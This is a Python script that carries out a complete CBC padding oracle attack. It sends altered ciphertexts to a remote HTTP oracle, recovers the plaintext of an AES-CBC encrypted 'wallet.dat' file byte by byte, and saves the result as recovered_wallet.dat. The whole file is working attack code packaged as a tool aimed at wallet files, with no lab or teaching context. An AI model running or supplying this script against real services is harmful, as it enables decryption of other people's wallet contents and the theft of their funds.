import sys
import argparse
import requests
import logging
from base64 import b64encode
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

BLOCK_SIZE = 16

logging.basicConfig(level=logging.INFO, format='%(asctime)s %(levelname)s: %(message)s')

def split_blocks(data, block_size=BLOCK_SIZE):
    return [data[i:i+block_size] for i in range(0, len(data), block_size)]

def query_oracle_http(oracle_url, ciphertext_bytes):
    payload = {
        "ciphertext": b64encode(ciphertext_bytes).decode()
    }
    try:
        response = requests.post(oracle_url, json=payload, timeout=5)
        response.raise_for_status()
        result = response.json()
        return result.get("valid_padding", False)
    except Exception as e:
        logging.error(f"Oracle query failed: {e}")
        return False

def attack(ciphertext, oracle_func, verbose=False):
    blocks = split_blocks(ciphertext)
    if len(blocks) < 2:
        raise ValueError("Ciphertext must be at least two blocks (IV + ciphertext)")

    recovered = b""
    for block_index in range(1, len(blocks)):
        recovered_block = bytearray(BLOCK_SIZE)
        intermediate = bytearray(BLOCK_SIZE)
        prev_block = bytearray(blocks[block_index - 1])
        curr_block = blocks[block_index]

        for byte_pos in reversed(range(BLOCK_SIZE)):
            padding_value = BLOCK_SIZE - byte_pos

            for i in range(byte_pos + 1, BLOCK_SIZE):
                prev_block[i] = intermediate[i] ^ padding_value

            found = False
            for guess in range(256):
                original_byte = prev_block[byte_pos]
                prev_block[byte_pos] = guess
                test_cipher = bytes(prev_block) + curr_block

                if oracle_func(test_cipher):
                    intermediate[byte_pos] = guess ^ padding_value
                    recovered_block[byte_pos] = intermediate[byte_pos] ^ blocks[block_index - 1][byte_pos]
                    if verbose:
                        logging.info(f"Block {block_index} byte {byte_pos} recovered: 0x{recovered_block[byte_pos]:02x}")
                    found = True
                    break
                prev_block[byte_pos] = original_byte

            if not found:
                raise RuntimeError(f"Failed to find valid padding byte at block {block_index}, position {byte_pos}")

        recovered += recovered_block

    padding_len = recovered[-1]
    if padding_len < 1 or padding_len > BLOCK_SIZE:
        raise ValueError("Invalid padding length in recovered plaintext")
    if recovered[-padding_len:] != bytes([padding_len]) * padding_len:
        raise ValueError("Invalid padding bytes in recovered plaintext")
    return recovered[:-padding_len]

def main():
    parser = argparse.ArgumentParser(description="Customizable Padding Oracle Attack Script")
    parser.add_argument("wallet_file", help="Path to wallet.dat file (AES-CBC encrypted)")
    parser.add_argument("--oracle-url", required=True, help="Remote oracle HTTP URL (POST with JSON {'ciphertext': base64})")
    parser.add_argument("--verbose", action="store_true", help="Enable verbose logging")
    args = parser.parse_args()

    with open(args.wallet_file, "rb") as f:
        ciphertext = f.read()

    if len(ciphertext) % BLOCK_SIZE != 0:
        logging.error("Ciphertext length is not a multiple of block size")
        sys.exit(1)

    oracle_func = lambda ct: query_oracle_http(args.oracle_url, ct)

    plaintext = attack(ciphertext, oracle_func, verbose=args.verbose)

    output_file = "recovered_wallet.dat"
    with open(output_file, "wb") as f:
        f.write(plaintext)
    logging.info(f"Attack complete. Recovered plaintext saved to {output_file}")

if __name__ == "__main__":
    main()
